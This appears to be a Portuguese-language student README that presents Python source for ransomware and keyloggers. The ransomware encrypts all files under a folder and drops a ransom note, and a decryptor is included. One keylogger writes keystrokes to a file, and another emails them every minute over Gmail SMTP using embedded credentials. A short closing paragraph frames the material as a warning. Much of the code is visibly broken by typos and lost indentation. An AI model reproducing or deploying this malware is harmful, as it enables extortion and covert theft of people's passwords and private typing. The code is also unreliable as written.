# keylogger

### No python digitamos:

```bash
from cryptography.fernet import Fernet 
import os 

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key,", "rb").read()

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo,"rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivo in os.walk(diretorio):
        for nome in arquivo:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def criar_mensagem_resgate():
    with open("LEIA ESSA PARADA.txt", "w") as f:
        f.write("seus arquivos foram roubados!\n")
        f.write("envia 1 kwanza se nao ja era!\n")
        f.write("depois disso eu vejo se devolvo!\n")

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("virus ta rodando pae")

if __name__=="__main__":
    main()

```

### Terminal 

python .\ransoware.py


com isso, todos os dados foram criptografados, seja senhas e dados confidensiais. a chave para desciptografar esta em chave.key


### Descriptografando

``` bash
from cryptography.fernet import Fernet 
import os 
def carregar_chave():
return oprn("chave.key", "rb").read()

def desciptografar_arquivo(arquivo, chave):
f = Fernet(chave)
with open(arquivo, "rb") as file:
dados = file.read()
dados_descriptografados = f.decrypt(dados)
with open(arquivo, "wb") as file:
file.write(dados_descriptografados)

def encontar_arquivos(diretorio):
 lista = []
    for raiz, _, arquivo in os.walk(diretorio):
        for nome in arquivo:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
  chave = carregar_chave()
  arquivos = encontrar_arquivos("test_files")
  for arquivo in arquivos:
    descriptografar_arquivo(arquivo, chave)
  print("Arquivo recuperado")

if __name__=="__main__":
    main()
   
```

## Keylogger

primeiro baixar a biblioteca pynput
pip install pynput

depois devemos rodar 
python.\keylogger.py

e em seguida 
pip install secure-smtplib

No arquivo keylogger.pyw Devemos colocar o código:

``` bash
from pynput import keyboard

IGNORAR = {

keyboard.Key.shift,

keyboard.Key.shift_r,

keyboard.Key.ctrl_l,

keyboard.Key.ctrl_r,

keyboard.Key.alt_l,

keyboard.Key.alt_r,

keyboard.Key.caps_lock,

keyboard.Key.cmd

}

def on_press(key):

try:

# se for uma tecla "normal" (letra, número, simboolo)

with open("log.txt", "a", encoding="utf-8") as f:

f.write(key.char)

except AttributeError:

with open("log.txt", "a", encoding="utf-9") as f:

if key == keyboard.Key.space:

f.write(" ")

elif key == keyboard.Key.enter:

f.write("\n")

elif key == keyboard.Key.tab: f.write("\t")

elif key == keyboard.Key.backspace: f.write(" ")

elif key == keyboard.Key.esc: f.write(" [ESC] ")

elif key in IGNORAR:

pass

else:

f.write(f"[{key}] ")

with keyboard.Listener(on_press=on_press) as listener:

listener.join()

```

No keylogger_email.py

```bash
from pynput import keyboard

import smtplib

from email.mime.text import MIMEText

from threading import Timer

#CONFIGURAÇÕES DE E-MAIL

EMAIL_ORIGEM = "demokeyloggere@gmail.com"

EMAIL_DESTINO= "denokeylogger@@gmail.com"

SENHA_EMAIL = "wxee vdxg 1kws lbyi"

def enviar_email():

global log

if log:

msg = MIMEText(log)

msg['SUBJECT'] = "Dados capturados pelo keylogger"

msg['From'] = EMAIL_ORIGEM

msg[To]= EMAIL_DESTINO

try:

server = smtplib.SMTP("smtp.gmail.com", 587)

server.starttls()

I

server.login(EMAIL_ORIGEM, SENHA_EMAIL)

server.send_message(msg)

server.quit()

except Exception as e:

print("Erro ao enviar", e)

log = ""

# Agendar o envio a cada 60 segundos

Timer(60, enviar_email).start()

def on_press(key):

global log

try:

log+= key.char

except AttributeError:

if key == keyboard.Key.space:

log +=""

elif key == keyboard.Key.enter:

log += "\n"

else:

pass # Ignorar control, shift, etc...

# Inicia o keylogger e o envio automático

with keyboard.Listener(on_press=on_press) as listener:

enviar_email()

listener.join()

elif keyboard.Key.backspace:

log+="[<]"
```


Se o código estiver correto, as saídas vão aparecer em um novo arquivo. As palavras só serão gravadas caso a pessoa der enter.


## conclusão 

É de suma importância sempre se atentar a links que clicamos, arquivos que baixamos e executamos, pois com umas simples linhas em python uma pessoa maliciosa tem acesso a tudo que você digita por via ao keylogger, ou criptografar nosso arquivos com ransoware.








